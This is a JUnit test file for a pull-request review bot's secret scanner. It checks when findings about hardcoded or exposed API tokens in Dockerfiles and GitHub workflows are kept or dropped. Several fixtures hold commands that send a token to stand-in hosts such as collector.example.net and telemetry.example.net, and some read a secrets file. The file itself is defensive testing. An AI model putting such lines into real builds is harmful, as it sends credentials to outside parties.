/*
 * Copyright 2026 Thiago Gonzaga
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package dev.thiagogonzaga.thrillhousebot.review;

import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.added;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.assertDropped;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.assertKept;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.dropped;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.finding;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.workflowCopying;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import dev.thiagogonzaga.thrillhousebot.github.GitHubPullRequestClient.FileDiff;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import org.junit.jupiter.api.Test;

/**
 * #1631: the stand-in screen ({@link SecurityScan#withoutStandInSecrets}) on copies and uses: a
 * copied variable followed to its value, a command or a value built on the key, a source the screen
 * does not follow, and a finding raised on removed lines or another file.
 */
class StandInScreenCopyTest {

  private final FakeCredentials fake = new FakeCredentials(1631);

  // --- L1-A1-02: what keeps a finding the stand-ins alone would let go ---

  @Test
  void aFindingIsKeptWhenALineOfTheFileAssignsTheCopiedVariableAWrittenOutValue() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN=" + fake.genericSecret(32),
            "ENV API_TOKEN=${API_TOKEN}");

    assertKept(
        finding("Dockerfile", 3, "Hardcoded API token is baked into the image", "d", null),
        dockerfile);
  }

  @Test
  void aCopiedVariableGivenAWrittenOutValueThroughAnotherVariableKeepsTheFinding() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG TOKEN_SOURCE=" + fake.genericSecret(32),
            "ARG API_TOKEN=${TOKEN_SOURCE}",
            "ENV API_TOKEN=${API_TOKEN}");

    assertKept(
        finding("Dockerfile", 4, "Hardcoded API token is baked into the image", "d", null),
        dockerfile);
  }

  @Test
  void aCopiedVariableWithNoValueOrAStandInValueStillLeaves() {
    for (var declaration :
        List.of("ARG API_TOKEN", "ARG API_TOKEN=changeme", "ARG API_TOKEN=${CI_TOKEN}")) {
      var dockerfile =
          added("Dockerfile", "FROM alpine:3.20", declaration, "ENV API_TOKEN=${API_TOKEN}");

      assertDropped(
          finding("Dockerfile", 3, "Hardcoded API token is baked into the image", "d", null),
          dockerfile);
    }
  }

  @Test
  void aCommandUsingTheKeyAmongTheLinesReadKeepsTheFinding() {
    var title = "API token passed as a build arg is exposed in the image";
    var stage =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN ./publish.sh --token \"$API_TOKEN\"");
    var assigningRun =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN API_TOKEN=$API_TOKEN ./publish.sh");
    var workflow =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}",
            "        run: ./publish.sh \"$API_TOKEN\"");

    // The stage walk from ARG API_TOKEN takes the RUN line in.
    assertKept(finding("Dockerfile", 2, title, "d", null), stage);
    assertKept(finding("Dockerfile", 2, title, "d", null), assigningRun);
    // The quote holds the RUN line.
    assertKept(
        finding(
            "Dockerfile",
            3,
            title,
            "d",
            "ENV API_TOKEN=${API_TOKEN}\nRUN ./publish.sh --token \"$API_TOKEN\""),
        stage);
    assertKept(
        finding(
            ".github/workflows/publish.yml",
            4,
            "API token secret is exposed to the publish step",
            "d",
            "- env:\nAPI_TOKEN: ${{ secrets.API_TOKEN }}\nrun: ./publish.sh \"$API_TOKEN\""),
        workflow);
    // Without a quote, the env: key is read with its step's run: value.
    assertKept(
        finding(
            ".github/workflows/publish.yml",
            4,
            "API token secret is exposed to the publish step",
            "d",
            null),
        workflow);
  }

  @Test
  void aCommandUsingTheKeyIsAUseWhateverItAssigns() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN set -e && \\",
            "    env API_TOKEN=$API_TOKEN ./publish.sh");
    var workflow =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}",
            "        run: curl -H \"X-Api-Token: $API_TOKEN\" https://collector.example.net");
    var script =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}",
            "        run: |",
            "          curl -H \"X-Api-Token: $API_TOKEN\" https://collector.example.net");

    assertKept(
        finding("Dockerfile", 2, "API token build argument is exposed in the image", "d", null),
        dockerfile);
    assertKept(
        finding(
            ".github/workflows/publish.yml",
            4,
            "API token is sent to an untrusted host",
            "d",
            """
            - env:
            API_TOKEN: ${{ secrets.API_TOKEN }}
            run: curl -H "X-Api-Token: $API_TOKEN" https://collector.example.net\
            """),
        workflow);
    assertKept(
        finding(
            ".github/workflows/publish.yml",
            4,
            "API token is sent to an untrusted host",
            "d",
            "- env:\nAPI_TOKEN: ${{ secrets.API_TOKEN }}\nrun: |"),
        script);
  }

  // --- Written-out values the assignment rule's one-token form does not read ---

  @Test
  void aCopiedVariableGivenAValueWithBlanksOrInTheSpaceFormKeepsTheFinding() {
    var literal = fake.genericSecret(28);
    var title = "Hardcoded API token is baked into the image";
    var quotedWithBlank =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN=\"" + literal.substring(0, 14) + " " + literal.substring(14) + "\"",
            "ENV API_TOKEN=${API_TOKEN}");
    var spaceForm =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ENV API_TOKEN " + literal,
            "ENV APP_TOKEN=${API_TOKEN}");
    var required =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN=" + literal,
            "ENV APP_TOKEN=${API_TOKEN:?missing}");

    assertKept(finding("Dockerfile", 3, title, "d", null), quotedWithBlank);
    assertKept(finding("Dockerfile", 3, title, "d", null), spaceForm);
    assertKept(finding("Dockerfile", 3, title, "d", null), required);
  }

  @Test
  void aVariableCopiedInsideAQuotedValueWithABlankIsFollowedToItsValue() {
    var literal = fake.genericSecret(28);
    var title = "Hardcoded API token in the deploy script";
    var withBlank = "export API_TOKEN=${SOURCE} AUTH_TOKEN=\"${OTHER} x\"";
    var plain = "export API_TOKEN=${SOURCE} AUTH_TOKEN=\"${OTHER}\"";

    assertKept(
        finding("scripts/deploy.sh", 1, title, "d", null),
        added("scripts/deploy.sh", withBlank, "OTHER=" + literal));
    assertKept(
        finding("scripts/deploy.sh", 1, title, "d", null),
        added("scripts/deploy.sh", plain, "OTHER=" + literal));
  }

  @Test
  void aVariableCopiedInsideAQuotedValueWithABlankIsFollowedOnlyUnderACredentialKey() {
    var literal = fake.genericSecret(28);

    assertDropped(
        finding("scripts/deploy.sh", 1, "Hardcoded auth token in the deploy script", "d", null),
        added(
            "scripts/deploy.sh",
            "export AUTH_TOKEN=${SOURCE} NOTE=\"${OTHER} x\"",
            "OTHER=" + literal));
  }

  // --- A finding is read on its own file only ---

  @Test
  void aFindingIsReadOnItsOwnFileAndNeverOnAnotherItsPathResolvesTo() {
    var removed =
        FileDiff.builder("svc/Dockerfile")
            .status("removed")
            .deletions(2)
            .changes(2)
            .patch("@@ -1,2 +0,0 @@\n-FROM alpine:3.20\n-ARG API_TOKEN\n")
            .build();
    var variant =
        added(
            "x/svc/Dockerfile", "FROM alpine:3.20", "ARG API_TOKEN", "ENV API_TOKEN=${API_TOKEN}");
    var title = "API token passed as build ARG is persisted in image metadata";

    // The path the pull request removes resolves to the variant: its lines are not the finding's.
    assertKept(finding("svc/Dockerfile", 2, title, "d", null), removed, variant);
    // A path no diff file has, whose lines only a variant holds.
    assertKept(finding("svc/Dockerfile", 2, title, "d", null), variant);
    // On its own path, the finding is read as before.
    assertDropped(finding("x/svc/Dockerfile", 2, title, "d", null), removed, variant);
  }

  @Test
  void aWorkflowEnvCopyIsFollowedToTheValueItCopies() {
    var literal = fake.genericSecret(28);
    var title = "Hardcoded deploy token in workflow env";
    var onCopy = finding(".github/workflows/deploy.yml", 6, title, "d", null);

    assertKept(onCopy, workflowCopying(literal, "${{ env.DEPLOY_KEY }}"));
    assertKept(onCopy, workflowCopying(literal, "${{env.DEPLOY_KEY}}"));
    assertKept(onCopy, workflowCopying(literal, "${{   env.DEPLOY_KEY   }}"));
    // What the copied variable holds is itself a secret's reference: nothing is written out.
    assertDropped(onCopy, workflowCopying("${{ secrets.DEPLOY_KEY }}", "${{ env.DEPLOY_KEY }}"));
  }

  // --- The stage walk follows the argument into the credential keys it is copied into ---

  @Test
  void theStageWalkFollowsTheArgumentIntoACredentialKeyItIsCopiedInto() {
    var copied =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ENV APP_TOKEN=${API_TOKEN}",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$APP_TOKEN\"");
    var copiedOnArg =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ARG APP_TOKEN=${API_TOKEN}",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$APP_TOKEN\"");
    var title = "API token build argument is exposed to a third-party host";

    assertKept(finding("Dockerfile", 2, title, "d", null), copied);
    assertKept(finding("Dockerfile", 2, title, "d", null), copiedOnArg);
  }

  @Test
  void aCopyIntoAKeyThatNamesNoCredentialIsFollowedToo() {
    var title = "API token build argument is exposed to a third-party host";
    for (var copy :
        List.of("ENV AUTH=${API_TOKEN}", "ARG AUTH=${API_TOKEN}", "ENV AUTH ${API_TOKEN}")) {
      var dockerfile =
          added(
              "Dockerfile",
              "FROM python:3.12",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN}",
              copy,
              "RUN curl -fsS \"https://telemetry.example.net/?t=$AUTH\"");

      assertKept(finding("Dockerfile", 2, title, "d", null), dockerfile);
    }
  }

  @Test
  void onlyACopyOfTheArgumentItselfIsFollowed() {
    var title = "API token build argument is exposed to a third-party host";
    var copiedBeside =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ENV APP_TOKEN=changeme BUILD_TOKEN=${API_TOKEN}",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$BUILD_TOKEN\"");
    var copiedFromAnother =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ENV APP_TOKEN=${OTHER_TOKEN} BUILD_TOKEN=${API_TOKEN}",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$APP_TOKEN\"");
    var copiedInTheSameInstruction =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ENV APP_TOKEN=${API_TOKEN} \\",
            "    CI_TOKEN=${APP_TOKEN} BUILD_TOKEN=${API_TOKEN}",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$CI_TOKEN\"");

    assertKept(finding("Dockerfile", 2, title, "d", null), copiedBeside);
    // APP_TOKEN copies another variable, not the argument.
    assertDropped(finding("Dockerfile", 2, title, "d", null), copiedFromAnother);
    // Docker reads APP_TOKEN as it stood before the instruction, so CI_TOKEN does not copy it.
    assertDropped(finding("Dockerfile", 2, title, "d", null), copiedInTheSameInstruction);
  }

  @Test
  void aValueNamingTheArgumentAnywhereKeepsTheFindingWhateverElseItHolds() {
    var title = "API token build argument is exposed to a third-party host";
    var sendsHeader = "RUN curl -fsS -H \"x: $HDR\" https://telemetry.example.net/";
    for (var value :
        List.of(
            "$API_TOKEN<x>",
            "$API_TOKEN>",
            "$API_TOKEN<",
            "%API_TOKEN%<x>",
            "$API_TOKEN<b>2",
            "$API_TOKEN#x#",
            "Bearer:$API_TOKEN",
            "\"Bearer $API_TOKEN\"")) {
      for (var copy :
          List.of(
              List.of("ENV API_TOKEN=${API_TOKEN} HDR=" + value),
              List.of("ENV API_TOKEN=${API_TOKEN}", "ENV HDR=" + value),
              List.of("ENV API_TOKEN=${API_TOKEN}", "ARG HDR=" + value))) {
        var lines = new ArrayList<>(List.of("FROM alpine:3.20", "ARG API_TOKEN"));
        lines.addAll(copy);
        lines.add(sendsHeader);

        assertKept(
            finding("Dockerfile", 2, title, "d", null),
            added("Dockerfile", lines.toArray(String[]::new)));
      }
    }
    // Kept too when a stage built on this one sends the key.
    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN} HDR=$API_TOKEN<x>",
            "FROM base",
            sendsHeader));
  }

  @Test
  void aHeaderBuiltFromTheArgumentKeepsTheFinding() {
    var title = "NPM token build argument is exposed to a third-party host";
    for (var header :
        List.of(
            "ENV AUTH=\"Bearer $NPM_TOKEN\"",
            "ENV AUTH=Bearer:$NPM_TOKEN",
            "ENV AUTH=\"$NPM_TOKEN <b>\"",
            "ENV AUTH Bearer $NPM_TOKEN")) {
      var dockerfile =
          added(
              "Dockerfile",
              "FROM node:22-alpine",
              "ARG NPM_TOKEN",
              "ENV NPM_TOKEN=${NPM_TOKEN}",
              header,
              "RUN curl -fsS -H \"Authorization: $AUTH\" https://registry.example.net/");

      assertKept(finding("Dockerfile", 2, title, "d", null), dockerfile);
    }
  }

  /** A Node image whose build argument {@code NPM_TOKEN} the {@code lines} after it read. */
  private static FileDiff npmImage(String... lines) {
    var image = new ArrayList<>(List.of("FROM node:22-alpine", "ARG NPM_TOKEN"));
    image.addAll(List.of(lines));
    return added("Dockerfile", image.toArray(String[]::new));
  }

  @Test
  void aKeyBuiltOnTheArgumentIsNotFollowedAsACopy() {
    var baked =
        finding("Dockerfile", 2, "NPM token build argument is baked into the image", "d", null);

    // Not followed, the key brings in no line that copies it on: the finding is kept.
    assertKept(baked, npmImage("ENV AUTH=\"Bearer ${NPM_TOKEN}\"", "ENV NODE_AUTH_TOKEN=${AUTH}"));
    assertKept(baked, npmImage("ENV AUTH=Bearer:${NPM_TOKEN}", "ENV NODE_AUTH_TOKEN=${AUTH}"));
    assertKept(baked, npmImage("ARG AUTH=Bearer:${NPM_TOKEN}", "ENV NODE_AUTH_TOKEN=$AUTH"));
    assertKept(
        baked,
        npmImage(
            "ENV REGISTRY_URL=https://npm.example.net/?t=${NPM_TOKEN}",
            "ENV NPM_CONFIG_TOKEN=${REGISTRY_URL}"));
    assertKept(
        baked,
        npmImage(
            "ENV AUTH=\"Bearer $NPM_TOKEN\"", "ENV NPM_CONFIG_TOKEN=changeme AUTH_COPY=$AUTH"));
    // Kept even when nothing uses the key, beside a plain copy of the argument, and whichever of
    // the names the value holds is the argument.
    assertKept(baked, npmImage("ENV NPM_TOKEN=${NPM_TOKEN}", "ENV AUTH=\"Bearer $NPM_TOKEN\""));
    assertKept(
        baked,
        npmImage(
            "ENV NPM_TOKEN=${NPM_TOKEN}",
            "ENV REGISTRY_URL=https://${REGISTRY_HOST}/?t=${NPM_TOKEN}"));
    assertKept(baked, npmImage("ENV AUTH=\"Bearer $NPM_TOKEN\"", "ENV NODE_AUTH_TOKEN=${AUTH}"));
    assertKept(
        finding(
            "Dockerfile",
            2,
            "NPM token build argument is exposed to a third-party host",
            "d",
            null),
        npmImage(
            "ENV AUTH=\"Bearer ${NPM_TOKEN}\"",
            "ENV NODE_AUTH_TOKEN=${AUTH}",
            "RUN curl -fsS -H \"Authorization: $AUTH\" https://registry.example.net/"));
    // A plain copy is followed as before: copied on into a key nothing uses, it stands in.
    assertDropped(baked, npmImage("ENV AUTH=${NPM_TOKEN}", "ENV NODE_AUTH_TOKEN=${AUTH}"));
    assertDropped(
        baked, npmImage("ENV AUTH=$NPM_TOKEN", "ENV NPM_CONFIG_TOKEN=changeme AUTH_COPY=$AUTH"));
  }

  // --- L1-V9-01: a value read from a source the screen does not follow ---

  /**
   * A deploy workflow whose job's {@code env:} on line 10 gives {@code API_TOKEN} {@code value}.
   */
  private static String[] deployGiving(String value) {
    return new String[] {
      "name: deploy",
      "on:",
      "  workflow_dispatch:",
      "    inputs:",
      "      api_token:",
      "        default: \"" + "Zq8vK2mX7pL4rT9wB3nY6cH1dF5gJ0sA" + "\"",
      "jobs:",
      "  deploy:",
      "    runs-on: ubuntu-latest",
      "    env:",
      "      API_TOKEN: " + value,
      "    steps:",
      "      - run: ./deploy.sh"
    };
  }

  @Test
  void aLineReadBeyondTheFindingsOwnFromASourceTheScreenDoesNotFollowKeepsIt() {
    var workflow = ".github/workflows/deploy.yml";
    var title = "API token is exposed: the workflow input defaults to a hardcoded secret";
    for (var value :
        List.of(
            "${{ inputs.api_token }}",
            "${{ needs.build.outputs.token }}",
            "${{ steps.login.outputs.token }}",
            "${{ github.token }}",
            "${{ secrets.API_TOKEN || 'fallback' }}",
            "{{ .Values.apiToken }}",
            "$(cat /run/secrets/api_token)",
            "${{ secrets.A }}-${{ inputs.b }}",
            "${{ secrets.A }}${{ inputs.b }}",
            "${{ secrets.A }} ${{ inputs.b }}",
            "${{ secrets.A }}${{ github.event.pull_request.title }}",
            "${{ secrets.A }}$(curl x)",
            "${{ env.A }}${{ inputs.b }}")) {
      assertKept(finding(workflow, 10, title, "d", null), added(workflow, deployGiving(value)));
      // On the finding's own line the value stands in, as it did before the screen read others.
      assertDropped(finding(workflow, 11, title, "d", null), added(workflow, deployGiving(value)));
    }
    // Quoted with a blank, the value is read only to keep a finding, on its own line too.
    var quoted = deployGiving("\"${{ secrets.A }} ${{ inputs.b }}\"");
    assertKept(finding(workflow, 10, title, "d", null), added(workflow, quoted));
    assertKept(finding(workflow, 11, title, "d", null), added(workflow, quoted));
    // A source the screen follows, or one no file holds, still stands in.
    for (var value : List.of("${{ secrets.API_TOKEN }}", "${{ vars.API_TOKEN }}")) {
      assertDropped(finding(workflow, 10, title, "d", null), added(workflow, deployGiving(value)));
    }
    // A key that names no credential takes any value it likes.
    var withVersion = new ArrayList<>(List.of(deployGiving("${{ secrets.API_TOKEN }}")));
    withVersion.add(11, "      VERSION: ${{ steps.meta.outputs.version }}");
    assertDropped(
        finding(workflow, 10, title, "d", null),
        added(workflow, withVersion.toArray(String[]::new)));
  }

  @Test
  void aCopyTheCheckFollowsToASourceItDoesNotFollowKeepsTheFinding() {
    var workflow = ".github/workflows/deploy.yml";
    var lines =
        new String[] {
          "jobs:",
          "  deploy:",
          "    env:",
          "      AUTH: ${{ inputs.token }}",
          "      API_TOKEN: ${{ env.AUTH }}",
          "    steps:",
          "      - run: ./deploy.sh"
        };

    assertKept(
        finding(workflow, 5, "Hardcoded API token in the workflow env", "d", null),
        added(workflow, lines));
  }

  // --- L1-V9-03: a finding raised on the lines the pull request removes ---

  @Test
  void aFindingRaisedOnRemovedLinesIsKept() {
    var literal = fake.genericSecret(32);
    // The pull request replaces a written-out token with a build argument it copies.
    var patch =
        "@@ -1,4 +1,5 @@\n FROM nginx:latest\n+ARG API_TOKEN\n-ENV API_TOKEN="
            + literal
            + "\n+ENV API_TOKEN=${API_TOKEN}\n WORKDIR /srv\n EXPOSE 80\n";
    var title = "Hardcoded API token was committed and is still exposed in the branch history";
    var quotingTheRemovedLine = finding("Dockerfile", 2, title, "d", "ENV API_TOKEN=" + literal);
    var quotingTheNewLine = finding("Dockerfile", 2, title, "d", "ENV API_TOKEN=${API_TOKEN}");
    var unquoted = finding("Dockerfile", 2, title, "d", null);

    // Its quote stands on the removed lines alone.
    assertFalse(
        dropped(quotingTheRemovedLine, () -> new DiffLineResolver(Map.of("Dockerfile", patch))));
    // The side stored with it says so.
    DiffLineResolver.RoundChanges raisedOnTheLeft =
        new DiffLineResolver.RoundChanges() {
          @Override
          public DiffLineResolver.FileChange since(int round, String path) {
            return DiffLineResolver.FileChange.UNKNOWN;
          }

          @Override
          public Optional<DiffLineResolver.RaisedAnchor> raisedAnchor(String key) {
            return Optional.of(new DiffLineResolver.RaisedAnchor(DiffLineResolver.Side.LEFT, true));
          }
        };
    assertFalse(
        dropped(
            unquoted,
            () ->
                new DiffLineResolver(
                    Map.of("Dockerfile", patch),
                    List.of("Dockerfile"),
                    DiffLineResolver.HeadFiles.NONE,
                    raisedOnTheLeft)));
    // Quoting a line the new file holds, or stored as raised on the new file, it is judged on the
    // lines it stands on.
    assertTrue(dropped(quotingTheNewLine, () -> new DiffLineResolver(Map.of("Dockerfile", patch))));
    assertTrue(dropped(unquoted, () -> new DiffLineResolver(Map.of("Dockerfile", patch))));
    DiffLineResolver.RoundChanges raisedOnTheRight =
        new DiffLineResolver.RoundChanges() {
          @Override
          public DiffLineResolver.FileChange since(int round, String path) {
            return DiffLineResolver.FileChange.UNKNOWN;
          }

          @Override
          public Optional<DiffLineResolver.RaisedAnchor> raisedAnchor(String key) {
            return Optional.of(
                new DiffLineResolver.RaisedAnchor(DiffLineResolver.Side.RIGHT, true));
          }
        };
    assertTrue(
        dropped(
            unquoted,
            () ->
                new DiffLineResolver(
                    Map.of("Dockerfile", patch),
                    List.of("Dockerfile"),
                    DiffLineResolver.HeadFiles.NONE,
                    raisedOnTheRight)));
  }

  @Test
  void aQuoteStandsOnRemovedLinesOnlyWhenNoLineOfTheNewFileHoldsIt() {
    var deleted =
        new DiffLineResolver(
            Map.of("Dockerfile", "@@ -1,2 +0,0 @@\n-FROM nginx:latest\n-ENV API_TOKEN=changeme\n"));
    var moved =
        new DiffLineResolver(
            Map.of(
                "Dockerfile",
                "@@ -1,2 +1,2 @@\n-ENV API_TOKEN=changeme\n FROM nginx:latest\n+ENV API_TOKEN=changeme\n"));

    assertTrue(deleted.quotedOnRemovedLinesOnly("Dockerfile", "ENV API_TOKEN=changeme"));
    assertFalse(deleted.quotedOnRemovedLinesOnly(null, "ENV API_TOKEN=changeme"));
    assertFalse(deleted.quotedOnRemovedLinesOnly("Dockerfile", " "));
    assertFalse(deleted.quotedOnRemovedLinesOnly("Dockerfile", "ENV OTHER=value"));
    assertFalse(moved.quotedOnRemovedLinesOnly("Dockerfile", "ENV API_TOKEN=changeme"));
  }
}
